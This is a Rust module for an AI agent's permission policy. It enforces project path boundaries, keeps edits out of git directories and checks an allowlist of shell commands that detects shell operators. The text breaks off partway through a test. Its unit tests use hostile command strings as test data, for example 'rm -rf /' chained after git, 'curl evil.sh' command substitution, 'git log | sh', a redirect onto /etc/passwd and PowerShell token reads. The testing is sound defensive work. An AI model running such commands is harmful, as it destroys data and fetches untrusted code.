//! Permission policy engine and path boundary enforcement.
//!
//! All path-handling tools must call `check_path` before any filesystem operation.
//! The policy tree is evaluated before every tool call in `ToolRegistry::execute`.

use serde_json::Value;
use std::path::{Path, PathBuf};

// ── Policy decision ───────────────────────────────────────────────────────────

/// Result of evaluating a permission policy.
///
/// `Allow` and `Trusted` both permit execution; they differ in whether the user
/// is still asked. Only a rule that *affirmatively vouched* for these specific
/// inputs may return `Trusted` - it suppresses the approval prompt. A rule that
/// merely has no objection (notably [`AllowAll`], the default when nothing is
/// configured) must return `Allow`, which still prompts. Collapsing the two
/// would make the default policy silently auto-approve every shell command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum PolicyDecision {
    /// Permitted, but still subject to the normal approval prompt.
    Allow,
    /// Explicitly allowlisted; safe to execute without prompting.
    Trusted,
    Deny(String),
}

impl PolicyDecision {
    /// Whether this decision permits execution at all (`Allow` or `Trusted`).
    pub fn is_permitted(&self) -> bool {
        !matches!(self, PolicyDecision::Deny(_))
    }
}

// ── Policy trait ──────────────────────────────────────────────────────────────

/// A composable, synchronous permission rule.
pub trait PermissionPolicy: Send + Sync {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision;
}

// ── Concrete rules ────────────────────────────────────────────────────────────

/// Deny any tool whose name matches the given glob pattern.
pub struct DenyToolRule {
    pattern: glob::Pattern,
}

impl DenyToolRule {
    pub fn new(pattern: &str) -> Self {
        Self {
            pattern: glob::Pattern::new(pattern).expect("invalid glob pattern"),
        }
    }
}

impl PermissionPolicy for DenyToolRule {
    fn evaluate(&self, tool_name: &str, _inputs: &Value) -> PolicyDecision {
        if self.pattern.matches(tool_name) {
            PolicyDecision::Deny(format!("tool '{}' is denied by policy", tool_name))
        } else {
            PolicyDecision::Allow
        }
    }
}

/// Allow any tool whose name matches the given glob pattern; deny otherwise.
pub struct AllowToolRule {
    pattern: glob::Pattern,
}

impl AllowToolRule {
    pub fn new(pattern: &str) -> Self {
        Self {
            pattern: glob::Pattern::new(pattern).expect("invalid glob pattern"),
        }
    }
}

impl PermissionPolicy for AllowToolRule {
    fn evaluate(&self, tool_name: &str, _inputs: &Value) -> PolicyDecision {
        if self.pattern.matches(tool_name) {
            PolicyDecision::Allow
        } else {
            PolicyDecision::Deny(format!("tool '{}' not in allowlist", tool_name))
        }
    }
}

/// Deny if any path-valued input starts with (or equals) the given prefix.
pub struct DenyPathPrefixRule {
    /// The prefix as written, and with symlinks resolved when it is absolute
    /// (`/etc` is `/private/etc` on macOS).
    prefixes: Vec<PathBuf>,
}

impl DenyPathPrefixRule {
    pub fn new(raw: &str) -> Self {
        let written = strip_verbatim_prefix(Path::new(raw));
        let mut prefixes = Vec::new();
        if written.is_absolute() {
            let resolved = strip_verbatim_prefix(&resolve_existing_prefix(&written));
            if resolved != written {
                prefixes.push(resolved);
            }
        }
        prefixes.push(written);
        Self { prefixes }
    }
}

impl PermissionPolicy for DenyPathPrefixRule {
    fn evaluate(&self, _tool_name: &str, inputs: &Value) -> PolicyDecision {
        if let Some(obj) = inputs.as_object() {
            for key in ["path", "file_path", "directory", "dir", "pattern"] {
                if let Some(Value::String(p)) = obj.get(key) {
                    let candidate = strip_verbatim_prefix(&normalize_path(Path::new(p)));
                    if self.prefixes.iter().any(|x| candidate.starts_with(x)) {
                        return PolicyDecision::Deny(format!(
                            "access to path '{}' is denied by policy",
                            p
                        ));
                    }
                }
            }
        }
        PolicyDecision::Allow
    }
}

/// Deny if any path-valued input escapes the configured project root.
pub struct PathBoundaryRule {
    pub root: PathBuf,
}

impl PathBoundaryRule {
    /// Validate a single path against the project root.
    fn check(&self, raw: &str) -> PolicyDecision {
        let candidate_orig = Path::new(raw);

        // Resolve relative paths against the project root so that "foo.txt"
        // is treated as "<root>/foo.txt" rather than the process cwd.
        let owned;
        let candidate: &Path = if candidate_orig.is_absolute() {
            candidate_orig
        } else {
            owned = self.root.join(candidate_orig);
            &owned
        };

        if candidate.exists() {
            // Both sides canonicalized — handles symlinks and UNC prefix consistently.
            let resolved = match std::fs::canonicalize(candidate) {
                Ok(p) => p,
                Err(e) => {
                    return PolicyDecision::Deny(format!("cannot resolve path: {}", e));
                }
            };
            let root_canonical =
                std::fs::canonicalize(&self.root).unwrap_or_else(|_| normalize_path(&self.root));
            if resolved.starts_with(&root_canonical) {
                PolicyDecision::Allow
            } else {
                PolicyDecision::Deny(format!(
                    "path '{}' escapes project boundary '{}'",
                    resolved.display(),
                    self.root.display()
                ))
            }
        } else {
            // Non-existent path (e.g. a file about to be written). Resolve
            // symlinks in whatever prefix of it *does* exist - e.g. on
            // macOS, TempDir's base is under `/var`, itself a symlink to
            // `/private/var`. `self.root` was canonicalized by `check_path`
            // (resolving that symlink) before reaching here, but a brand
            // new file under it, left untouched, would not be - making an
            // otherwise-valid path look like it escapes the (canonicalized)
            // root. The root may still carry a `\\?\` verbatim prefix while
            // the candidate does not (or vice versa after this resolution),
            // so strip it from both sides before comparing, or an absolute
            // path *inside* the root is rejected as an escape: `D:\proj\new.md`
            // does not `starts_with` `\\?\D:\proj`.
            let resolved = strip_verbatim_prefix(&resolve_existing_prefix(candidate));
            let root_normalized = strip_verbatim_prefix(&normalize_path(&self.root));
            if resolved.starts_with(&root_normalized) {
                PolicyDecision::Allow
            } else {
                PolicyDecision::Deny(format!(
                    "path '{}' escapes project boundary '{}'",
                    resolved.display(),
                    self.root.display()
                ))
            }
        }
    }
}

/// Strip Windows' `\\?\` verbatim prefix, so a canonicalized path and a plain one
/// can be compared component-wise.
///
/// `Path::canonicalize` returns verbatim paths on Windows (`\\?\D:\proj`) while a
/// path the model supplies is plain (`D:\proj\file`). Comparing the two directly
/// with `starts_with` always fails, since the verbatim prefix is a distinct leading
/// component. On non-Windows this is the identity.
fn strip_verbatim_prefix(path: &Path) -> PathBuf {
    #[cfg(windows)]
    {
        use std::path::{Component, Prefix};

        if let Some(Component::Prefix(p)) = path.components().next() {
            match p.kind() {
                // \\?\D:\... → D:\...
                Prefix::VerbatimDisk(letter) => {
                    let rest: PathBuf = path.components().skip(1).collect();
                    let mut out = PathBuf::from(format!("{}:", letter as char));
                    out.push(&rest);
                    return out;
                }
                // \\?\UNC\server\share\... → \\server\share\...
                Prefix::VerbatimUNC(server, share) => {
                    let rest: PathBuf = path.components().skip(1).collect();
                    let mut out = PathBuf::from(r"\\");
                    out.push(server);
                    out.push(share);
                    out.push(&rest);
                    return out;
                }
                _ => {}
            }
        }
    }
    path.to_path_buf()
}

impl PermissionPolicy for PathBoundaryRule {
    fn evaluate(&self, _tool_name: &str, inputs: &Value) -> PolicyDecision {
        // Check all string values in the inputs object that look like paths
        if let Some(obj) = inputs.as_object() {
            for key in ["path", "file_path", "directory", "dir", "pattern"] {
                if let Some(Value::String(p)) = obj.get(key) {
                    let decision = self.check(p);
                    if decision != PolicyDecision::Allow {
                        return decision;
                    }
                }
            }
        }
        PolicyDecision::Allow
    }
}

/// Trust a shell command (`bash`, `powershell`) that only runs one of the
/// permitted programs.
pub struct BashCommandAllowlist {
    pub allowed_programs: Vec<String>,
}

impl PermissionPolicy for BashCommandAllowlist {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision {
        let powershell = tool_name == "powershell";
        if tool_name != "bash" && !powershell {
            return PolicyDecision::Allow;
        }
        let cmd = inputs.get("command").and_then(|v| v.as_str()).unwrap_or("");

        // A command with an active shell operator is NEVER Trusted: only the
        // first token is checked against the allowlist, so `ls && rm -rf /`
        // would let an allowed program silently smuggle in arbitrary ones.
        // It is, however, `Allow` - not `Deny`. The approval prompt shows the
        // user the ENTIRE command verbatim, so nothing is hidden; an explicit
        // approval of `mkdir x && cd x && cargo init` is informed consent to
        // exactly that chain. Hard-denying here produced a contradiction: the
        // user was prompted, said yes, and the command was then silently
        // refused anyway - which broke every local model's natural
        // `cd <dir> && <cmd>` workflow (the bash tool starts each call at the
        // workspace root, so chaining is the only way to run inside a subdir).
        let more_than_words = if powershell {
            !is_plain_powershell(cmd)
        } else {
            find_active_shell_operator(cmd).is_some()
        };
        if more_than_words {
            return PolicyDecision::Allow;
        }

        let program = cmd.split_whitespace().next().unwrap_or("");
        // Trusting `git` trusts what reads: the list says which programs may
        // run, not that the user accepts to lose or publish work.
        let git = crate::llm::tools::git_adapter::inspect(tool_name, inputs, Path::new("."));
        if git.is_some_and(|call| call.class > crate::git::policy::GitClass::Read) {
            return PolicyDecision::Allow;
        }
        if self.allowed_programs.iter().any(|p| p == program) {
            // Vouched for: the program is on the user's allowlist and the
            // command carries no active shell operator, so it cannot smuggle in
            // anything else. Safe to run without re-prompting every time.
            PolicyDecision::Trusted
        } else {
            // NOT on the allowlist -> `Allow`, NOT `Deny`. The allowlist decides
            // only what runs *without a prompt* (Trusted); a command that isn't
            // on it is not forbidden, it simply must go through the normal
            // approval gate. Returning `Deny` here vetoed the command even after
            // the user explicitly approved it at the prompt (approval sets
            // `auto_approve`, which bypasses the approval check but NOT a policy
            // Deny), so e.g. an approved `mkdir exercice1` silently never ran.
            PolicyDecision::Allow
        }
    }
}

/// Whether PowerShell reads `cmd` as one command and literal arguments.
///
/// PowerShell runs code in more places than POSIX sh: `(...)`, `@(...)` and
/// `{...}` in an argument, and its quotes have Unicode variants. So this lists
/// the characters that mean nothing special, quoted or not, instead of the
/// operators: `git log --format="%h (%an)"` asks, which is the safe mistake.
pub(crate) fn is_plain_powershell(cmd: &str) -> bool {
    cmd.chars()
        .all(|c| c.is_alphanumeric() || " -_./\\:=,+~'\"*?[]^!%".contains(c))
}

/// Find the first shell operator in `cmd` that the shell would actually
/// interpret, skipping operator characters that are quoted or escaped.
///
/// Quoting rules mirror POSIX sh: single quotes make everything literal;
/// inside double quotes most metacharacters are literal but command
/// substitution (`` ` `` and `$(`) stays active; a backslash outside single
/// quotes escapes the next character.
pub fn find_active_shell_operator(cmd: &str) -> Option<&'static str> {
    let mut chars = cmd.chars().peekable();
    let mut in_single = false;
    let mut in_double = false;

    while let Some(c) = chars.next() {
        if in_single {
            if c == '\'' {
                in_single = false;
            }
            continue;
        }
        match c {
            '\\' => {
                chars.next();
            }
            '\'' if !in_double => in_single = true,
            '"' => in_double = !in_double,
            // Command substitution executes even inside double quotes.
            '`' => return Some("`"),
            '$' if chars.peek() == Some(&'(') => return Some("$("),
            _ if in_double => {}
            ';' => return Some(";"),
            '|' => return Some("|"),
            '&' => return Some("&"),
            '>' => return Some(">"),
            '<' => return Some("<"),
            '\n' => return Some("newline"),
            _ => {}
        }
    }
    None
}

// ── Combinators ───────────────────────────────────────────────────────────────

/// All children must Allow; short-circuits on first Deny.
pub struct AndPolicy(pub Vec<Box<dyn PermissionPolicy>>);

impl PermissionPolicy for AndPolicy {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision {
        // A Deny from any rule wins, so evaluation cannot short-circuit on
        // Trusted - doing so would let an allowlisted bash command skip the
        // deny_paths/deny_tools rules that follow it. Trust is only carried out
        // of the loop if every rule was consulted and none denied.
        let mut trusted = false;
        for rule in &self.0 {
            match rule.evaluate(tool_name, inputs) {
                PolicyDecision::Deny(reason) => return PolicyDecision::Deny(reason),
                PolicyDecision::Trusted => trusted = true,
                PolicyDecision::Allow => {}
            }
        }
        if trusted {
            PolicyDecision::Trusted
        } else {
            PolicyDecision::Allow
        }
    }
}

/// First permitting decision wins; short-circuits on it, preserving whether
/// that decision was `Trusted` (vouched for) or a plain `Allow`.
pub struct OrPolicy(pub Vec<Box<dyn PermissionPolicy>>);

impl PermissionPolicy for OrPolicy {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision {
        let mut last_deny = PolicyDecision::Deny("no rules matched".to_string());
        for rule in &self.0 {
            let d = rule.evaluate(tool_name, inputs);
            if d.is_permitted() {
                return d;
            }
            last_deny = d;
        }
        last_deny
    }
}

/// Inverts the child decision.
pub struct NotPolicy(pub Box<dyn PermissionPolicy>);

impl PermissionPolicy for NotPolicy {
    fn evaluate(&self, tool_name: &str, inputs: &Value) -> PolicyDecision {
        match self.0.evaluate(tool_name, inputs) {
            // Trusted is a stronger Allow, so it negates to Deny just the same;
            // negation must never manufacture trust out of a Deny.
            PolicyDecision::Allow | PolicyDecision::Trusted => {
                PolicyDecision::Deny("negated allow".to_string())
            }
            PolicyDecision::Deny(_) => PolicyDecision::Allow,
        }
    }
}

/// Always allows everything (useful as a no-op default).
pub struct AllowAll;

impl PermissionPolicy for AllowAll {
    fn evaluate(&self, _: &str, _: &Value) -> PolicyDecision {
        PolicyDecision::Allow
    }
}

// ── Public helper ─────────────────────────────────────────────────────────────

/// Check a single path against the project root. Returns `Err` with denial reason.
///
/// Relative paths are resolved against `root` before the boundary check.
/// The root is canonicalized if it exists so that symlinked temp dirs work correctly.
pub fn check_path(raw: &str, root: &Path) -> Result<(), String> {
    let canonical_root = root.canonicalize().unwrap_or_else(|_| root.to_path_buf());
    let resolved = if Path::new(raw).is_absolute() {
        raw.to_string()
    } else {
        canonical_root.join(raw).to_string_lossy().into_owned()
    };
    let rule = PathBoundaryRule {
        root: canonical_root,
    };
    let inputs = serde_json::json!({ "path": resolved });
    match rule.evaluate("", &inputs) {
        PolicyDecision::Deny(reason) => Err(reason),
        // A path boundary check only asks permitted-or-not; it never grants trust.
        d => {
            debug_assert!(d.is_permitted());
            Ok(())
        }
    }
}

/// [`check_path`] for a tool that writes: what is inside a git directory is
/// refused too. A hook or a setting written there would run with the user's
/// next git command.
pub fn check_edit_path(raw: &str, root: &Path) -> Result<(), String> {
    check_path(raw, root)?;
    let path = resolve_in(raw, root);
    let named = |path: &Path| {
        path.components().any(|part| {
            let name = part.as_os_str().to_string_lossy();
            // Windows drops trailing dots and spaces, and has short names.
            let name = name.trim_end_matches(['.', ' ']);
            name.eq_ignore_ascii_case(".git") || name.eq_ignore_ascii_case("git~1")
        })
    };
    // A linked worktree's, or a separate git directory, has any name.
    let is_git_dir = |dir: &Path| {
        dir.join("HEAD").is_file()
            && (dir.join("commondir").is_file()
                || (dir.join("objects").is_dir() && dir.join("refs").is_dir()))
    };
    let root = resolve_in(".", root);
    let inside = path.strip_prefix(&root).unwrap_or(&path);
    // Only up to the top of the working tree: a bare repository may hold its
    // worktrees.
    let mut within_git_dir = false;
    for dir in path.ancestors().skip(1).filter(|d| d.starts_with(&root)) {
        if dir.join(".git").exists() {
            break;
        }
        within_git_dir |= is_git_dir(dir);
    }
    if named(inside) || named(Path::new(raw)) || within_git_dir {
        return Err(format!("path '{raw}' is inside a git directory"));
    }
    Ok(())
}

/// The absolute path `raw` names under `root`, with symlinks resolved in the
/// part of it that exists. Two spellings of one file give one path.
pub(crate) fn resolve_in(raw: &str, root: &Path) -> PathBuf {
    let raw = Path::new(raw);
    let path = if raw.is_absolute() {
        raw.to_path_buf()
    } else {
        root.canonicalize()
            .unwrap_or_else(|_| root.to_path_buf())
            .join(raw)
    };
    strip_verbatim_prefix(&resolve_existing_prefix(&path))
}

/// `inputs` with its path arguments written the two other ways a
/// `deny_paths` rule may be: resolved and absolute, and relative to `root`.
pub(crate) fn other_spellings(inputs: &Value, root: &Path) -> Vec<Value> {
    let Some(object) = inputs.as_object() else {
        return Vec::new();
    };
    let resolved_root = resolve_in(".", root);
    let mut absolute = object.clone();
    let mut relative = object.clone();
    let mut any = false;
    for key in ["path", "file_path", "directory", "dir"] {
        let Some(Value::String(raw)) = object.get(key) else {
            continue;
        };
        any = true;
        let path = resolve_in(raw, root);
        if let Ok(inside) = path.strip_prefix(&resolved_root) {
            relative.insert(key.into(), Value::String(inside.display().to_string()));
        }
        absolute.insert(key.into(), Value::String(path.display().to_string()));
    }
    if any {
        vec![Value::Object(absolute), Value::Object(relative)]
    } else {
        Vec::new()
    }
}

/// Why `policy` denies this call, or `None`. Paths are also checked resolved
/// against `root`, so a rule holds however the path is spelled.
pub(crate) fn denial(
    policy: &dyn PermissionPolicy,
    tool_name: &str,
    inputs: &Value,
    root: &Path,
) -> Option<String> {
    let denied = |inputs: &Value| match policy.evaluate(tool_name, inputs) {
        PolicyDecision::Deny(reason) => Some(reason),
        PolicyDecision::Allow | PolicyDecision::Trusted => None,
    };
    denied(inputs).or_else(|| other_spellings(inputs, root).iter().find_map(denied))
}

// ── Private helpers ───────────────────────────────────────────────────────────

/// Resolve `..` components in a path without requiring the path to exist.
fn normalize_path(path: &Path) -> PathBuf {
    let mut result = PathBuf::new();
    for component in path.components() {
        match component {
            std::path::Component::ParentDir => {
                result.pop();
            }
            std::path::Component::CurDir => {}
            c => result.push(c),
        }
    }
    result
}

/// Resolve symlinks in the longest existing prefix of `path`, then append
/// whatever trailing components don't exist yet, lexically normalized.
///
/// A path that doesn't fully exist can't be `canonicalize`d outright, but
/// leaving it completely untouched breaks comparison against an
/// already-canonicalized root the moment any *existing* ancestor of the
/// path is itself a symlink - e.g. on macOS, where a temp directory lives
/// under `/var`, a symlink to `/private/var`: `root.canonicalize()`
/// resolves it, but a brand new file path under that same root, left as
/// plain `/var/...`, no longer shares a prefix with the resolved
/// `/private/var/...` root even though it's the same location.
fn resolve_existing_prefix(path: &Path) -> PathBuf {
    if path.exists() {
        return std::fs::canonicalize(path).unwrap_or_else(|_| normalize_path(path));
    }

    let mut tail = Vec::new();
    let mut current = path;
    loop {
        let (parent, name) = match (current.parent(), current.file_name()) {
            (Some(parent), Some(name)) => (parent, name),
            // Ran out of ancestors (reached a root component) without
            // finding anything that exists - nothing to resolve.
            _ => return normalize_path(path),
        };
        tail.push(name.to_os_string());
        if parent.exists() {
            let mut resolved =
                std::fs::canonicalize(parent).unwrap_or_else(|_| normalize_path(parent));
            for component in tail.into_iter().rev() {
                resolved.push(component);
            }
            return resolved;
        }
        current = parent;
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::TempDir;

    fn make_root() -> (TempDir, PathBuf) {
        let tmp = TempDir::new().unwrap();
        let root = std::fs::canonicalize(tmp.path()).unwrap();
        (tmp, root)
    }

    #[test]
    fn the_allowlist_trusts_plain_powershell_only() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["cargo".into(), "git".into(), "echo".into()],
        };
        let decide =
            |command: &str| rule.evaluate("powershell", &serde_json::json!({ "command": command }));
        for command in [
            "cargo test --test a_test",
            r"cargo build --manifest-path C:\work\é\Cargo.toml",
            "git status",
            "echo 'a b'",
        ] {
            assert_eq!(decide(command), PolicyDecision::Trusted, "{command}");
        }
        for command in [
            "echo (Remove-Item a)",
            "echo @(Remove-Item a)",
            "echo \"$(Remove-Item a)\"",
            "echo $env:TOKEN",
            r"echo C:\work\; Remove-Item a",
            r"echo \| Remove-Item",
            "echo a && del a",
            "echo a > b",
            "echo a\nRemove-Item a",
            "echo a\rRemove-Item a",
            "echo \u{2018}a\u{2019}",
            "echo { a }",
            "& cargo test",
            "git reset --hard",
            "Remove-Item a",
        ] {
            assert_eq!(decide(command), PolicyDecision::Allow, "{command}");
        }
    }

    #[test]
    fn absolute_path_outside_root_denied() {
        let (_tmp, root) = make_root();
        let rule = PathBoundaryRule { root };
        let d = rule.evaluate("read_file", &serde_json::json!({ "path": "/etc/passwd" }));
        assert!(matches!(d, PolicyDecision::Deny(_)));
    }

    /// Regression: an absolute path to a file that does not exist *yet*, inside the
    /// root, was denied as an escape.
    ///
    /// `canonicalize` yields a verbatim path on Windows (`\\?\D:\proj`), but a
    /// non-existent candidate cannot be canonicalized, so it stays plain
    /// (`D:\proj\new.md`). `starts_with` then compares a plain path against a
    /// verbatim one and fails. Every existing test used paths that exist, which take
    /// the canonicalize-both-sides branch and so never hit this.
    ///
    /// The visible symptom was write_file/read_file refusing perfectly ordinary
    /// paths inside the workspace with "escapes project boundary".
    /// These go through `check_path`, the entry point the tools actually call. That
    /// matters: `check_path` canonicalizes the root itself (yielding `\\?\D:\...` on
    /// Windows) while the candidate arrives from the model as a plain string. Tests
    /// that construct `PathBoundaryRule` directly from an already-canonical root
    /// derive the candidate from it too, so both sides carry the prefix and the bug
    /// is invisible - which is exactly why this went unnoticed.
    #[test]
    fn absolute_path_to_nonexistent_file_inside_root_allowed() {
        let tmp = TempDir::new().unwrap();
        let root = tmp.path(); // plain, un-canonicalized - as the caller supplies it
        let new_file = root.join("does-not-exist-yet.md");
        assert!(!new_file.exists(), "test requires a non-existent path");

        assert_eq!(
            check_path(new_file.to_str().unwrap(), root),
            Ok(()),
            "an absolute path inside the root must be allowed even when the file \
             does not exist yet",
        );
    }

    /// The exact shape that failed in the wild: `<root>\.crustly\crustly.md`, absent.
    #[test]
    fn absolute_path_to_nonexistent_file_in_subdir_allowed() {
        let tmp = TempDir::new().unwrap();
        let root = tmp.path();
        let subdir = root.join(".crustly");
        std::fs::create_dir_all(&subdir).unwrap();
        let new_file = subdir.join("crustly.md");
        assert!(!new_file.exists());

        assert_eq!(check_path(new_file.to_str().unwrap(), root), Ok(()));
    }

    /// The prefix fix must not weaken the boundary: a non-existent path *outside*
    /// the root is still an escape.
    #[test]
    fn absolute_path_to_nonexistent_file_outside_root_still_denied() {
        let tmp = TempDir::new().unwrap();
        let root = tmp.path();
        let outside = root
            .parent()
            .unwrap()
            .join("elsewhere-does-not-exist")
            .join("secret.md");

        assert!(
            check_path(outside.to_str().unwrap(), root).is_err(),
            "a non-existent path outside the root must still be denied",
        );
    }

    /// Regression (macOS CI failure): reproduces the exact failure mode
    /// with a real symlink, so it's caught on any platform rather than
    /// only on macOS, where a temp directory's own base lives under
    /// `/var`, itself a symlink to `/private/var`. `check_path`
    /// canonicalizes the root (resolving the symlink), but a non-existent
    /// candidate built from the unresolved symlinked root (exactly what
    /// `TempDir::path()` returns on macOS) was previously left completely
    /// untouched, so it no longer shared a prefix with the canonicalized
    /// root and was wrongly denied as an escape.
    #[cfg(unix)]
    #[test]
    fn absolute_path_to_nonexistent_file_through_a_symlinked_root_allowed() {
        let real_dir = TempDir::new().unwrap();
        let link_path = real_dir
            .path()
            .parent()
            .unwrap()
            .join(format!("symlink-root-{}", std::process::id()));
        std::os::unix::fs::symlink(real_dir.path(), &link_path).unwrap();

        // The caller passes the *symlinked* root, unresolved.
        let new_file = link_path.join("new-file.md");
        assert!(!new_file.exists());

        let result = check_path(new_file.to_str().unwrap(), &link_path);
        let _ = std::fs::remove_file(&link_path);
        assert_eq!(
            result,
            Ok(()),
            "a non-existent path under a symlinked root must be allowed"
        );
    }

    #[test]
    fn valid_path_inside_root_allowed() {
        let (_tmp, root) = make_root();
        let file = root.join("main.rs");
        std::fs::write(&file, "").unwrap();
        let rule = PathBoundaryRule { root };
        let d = rule.evaluate(
            "read_file",
            &serde_json::json!({ "path": file.to_str().unwrap() }),
        );
        assert_eq!(d, PolicyDecision::Allow);
    }

    #[test]
    fn and_policy_short_circuits_on_deny() {
        use std::sync::atomic::{AtomicBool, Ordering};
        use std::sync::Arc;

        struct PanicIfCalled(Arc<AtomicBool>);
        impl PermissionPolicy for PanicIfCalled {
            fn evaluate(&self, _: &str, _: &Value) -> PolicyDecision {
                self.0.store(true, Ordering::SeqCst);
                PolicyDecision::Allow
            }
        }

        let called = Arc::new(AtomicBool::new(false));
        let policy = AndPolicy(vec![
            Box::new(DenyToolRule::new("bash")),
            Box::new(PanicIfCalled(called.clone())),
        ]);
        let d = policy.evaluate("bash", &serde_json::json!({}));
        assert!(matches!(d, PolicyDecision::Deny(_)));
        assert!(
            !called.load(Ordering::SeqCst),
            "second rule must not be evaluated"
        );
    }

    #[test]
    fn or_policy_short_circuits_on_allow() {
        use std::sync::atomic::{AtomicBool, Ordering};
        use std::sync::Arc;

        struct PanicIfCalled(Arc<AtomicBool>);
        impl PermissionPolicy for PanicIfCalled {
            fn evaluate(&self, _: &str, _: &Value) -> PolicyDecision {
                self.0.store(true, Ordering::SeqCst);
                PolicyDecision::Deny("second".to_string())
            }
        }

        let called = Arc::new(AtomicBool::new(false));
        let policy = OrPolicy(vec![
            Box::new(AllowAll),
            Box::new(PanicIfCalled(called.clone())),
        ]);
        let d = policy.evaluate("read_file", &serde_json::json!({}));
        assert_eq!(d, PolicyDecision::Allow);
        assert!(
            !called.load(Ordering::SeqCst),
            "second rule must not be evaluated"
        );
    }

    #[test]
    fn bash_allowlist_trusts_listed_prompts_for_unlisted() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["cargo".to_string(), "git".to_string()],
        };
        // Allowlisted -> Trusted (runs without a prompt).
        assert_eq!(
            rule.evaluate("bash", &serde_json::json!({ "command": "cargo test" })),
            PolicyDecision::Trusted
        );
        // Not allowlisted (and no shell operator) -> Allow, NOT Deny: it must
        // reach the approval prompt so the user can permit it. The allowlist
        // decides only what runs *without* prompting, it is not a hard wall.
        assert_eq!(
            rule.evaluate("bash", &serde_json::json!({ "command": "rm -rf ." })),
            PolicyDecision::Allow
        );
    }

    /// Regression for the reported bug: an approved `mkdir exercice1` (mkdir is
    /// not on the read-only allowlist) silently never ran, because the allowlist
    /// returned Deny for it and Deny short-circuits execution even after the
    /// user approves. A plain, operator-free non-allowlisted command must be
    /// `Allow` (prompt), not `Deny`.
    #[test]
    fn bash_allowlist_allows_unlisted_operator_free_command_to_reach_approval() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["ls".to_string(), "cat".to_string()],
        };
        assert_eq!(
            rule.evaluate("bash", &serde_json::json!({ "command": "mkdir exercice1" })),
            PolicyDecision::Allow
        );
    }

    /// The critical invariant: a command with an active shell operator is
    /// NEVER Trusted (the allowlist checks only the first token, so
    /// `git status && rm -rf /` would smuggle past it). It IS allowed to reach
    /// the approval prompt - the prompt shows the full command verbatim, so an
    /// explicit approval is informed consent - which is why this asserts
    /// `Allow`, not `Deny`: hard-denying meant the user was prompted, approved,
    /// and the command was then silently refused anyway.
    #[test]
    fn bash_allowlist_never_trusts_shell_operator_chaining() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["git".to_string(), "cargo".to_string()],
        };
        for cmd in [
            "git status && rm -rf /",
            "git status & rm -rf /",
            "git status; rm -rf /",
            "cargo run || rm -rf /",
            "git log | sh",
            "cargo run `curl evil.sh`",
            "git status $(rm -rf /)",
            "git log > /etc/passwd",
            "git diff < <(curl evil.sh)",
            // command substitution stays active inside double quotes
            "git commit -m \"x $(rm -rf /)\"",
            "git commit -m \"x `rm -rf /`\"",
            // the workflow that motivated Allow-not-Deny
            "mkdir exercice1 && cd exercice1 && cargo init --name hello_world",
        ] {
            assert_eq!(
                rule.evaluate("bash", &serde_json::json!({ "command": cmd })),
                PolicyDecision::Allow,
                "operator command must prompt (Allow) - never Trusted, never Deny: {}",
                cmd
            );
        }
    }

    #[test]
    fn bash_allowlist_permits_quoted_operator_characters() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["git".to_string(), "rg".to_string()],
        };
        for cmd in [
            "git log --grep \"fix; bug\"",
            "rg \"TODO|FIXME\" src/",
            "git log --grep=\"a>b\"",
            "git log --grep 'all of ; | & > < are literal here'",
            // single quotes make even substitution literal
            "git log --grep 'price is $(high)'",
            "git log --grep fix\\;bug",
        ] {
            assert_eq!(
                rule.evaluate("bash", &serde_json::json!({ "command": cmd })),
                PolicyDecision::Trusted,
                "command must be allowed: {}",
                cmd
            );
        }
    }

    /// P1: a trusted `git` is trusted to read.
    #[test]
    fn bash_allowlist_does_not_vouch_for_git_writes() {
        let rule = BashCommandAllowlist {
            allowed_programs: vec!["git".to_string(), "env".to_string()],
        };
        for cmd in [
            "git reset --hard",
            "git push --force",
            "git clean -fdx",
            "git stash drop",
            "git commit -m x",
            "env git stash drop",
        ] {
            assert_eq!(
                rule.evaluate("bash", &serde_json::json!({ "command": cmd })),
                PolicyDecision::Allow,
                "{cmd}"
            );
        }
    }

    /// AT-3.
    #[test]
    fn edits_stay_out_of_git_directories() {
        let (_tmp, root) = make_root();
        for dir in [".git/hooks", "linked", "bare/objects", "bare/refs", "src"] {
            std::fs::create_dir_all(root.join(dir)).unwrap();
        }
        std::fs::write(root.join("linked/HEAD"), "").unwrap();
        std::fs::write(root.join("linked/commondir"), "").unwrap();
        std::fs::write(root.join("bare/HEAD"), "").unwrap();
        for path in [
            ".git/hooks/pre-commit",
            ".git",
            "sub/.git/config",
            ".GIT/config",
            "src/../.git/config",
            "linked/hooks/x",
            "bare/hooks/x",
        ] {
            assert!(check_edit_path(path, &root).is_err(), "{path}");
            let absolute = root.join(path);
            assert!(check_edit_path(absolute.to_str().unwrap(), &root).is_err());
        }
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(root.join(".git"), root.join("src/link")).unwrap();
            assert!(check_edit_path("src/link/hooks/x", &root).is_err());
        }
        for path in [".gitignore", ".github/x.yml", "src/git/mod.rs", "new/a"] {
            assert_eq!(check_edit_path(path, &root), Ok(()), "{path}");
        }
        // A worktree inside a bare repository.
        let worktree = root.join("bare/main");
        std::fs::create_dir_all(&worktree).unwrap();
        std::fs::write(worktree.join(".git"), "gitdir: ../worktrees/main").unwrap();
        assert_eq!(check_edit_path("src/a.rs", &worktree), Ok(()));
        assert_eq!(check_edit_path("bare/main/src/a.rs", &root), Ok(()));
        assert!(check_edit_path("bare/main/.git", &root).is_err());
        assert!(check_edit_path("hooks/x", &root.join("bare")).is_err());
    }

    /// The default policy has no opinion, so it must never confer trust - if it
    /// did, every shell command on the system would run without an approval
    /// prompt the moment no allowlist was configured.
    #[test]
    fn allow_all_never_confers_trust() {
        assert_eq!(
            AllowAll.evaluate("bash", &serde_json::json!({ "command": "rm -rf /" })),
            PolicyDecision::Allow
        );
    }

    /// Trust must not short-circuit past the deny rules that follow it, or an
    /// allowlisted program would escape deny_tools/deny_paths entirely.
    #[test]
    fn and_policy_denies_trusted_command_that_a_later_rule_rejects() {
        let policy = AndPolicy(vec![
            Box::new(BashCommandAllowlist {
                allowed_programs: vec!["ls".to_string()],
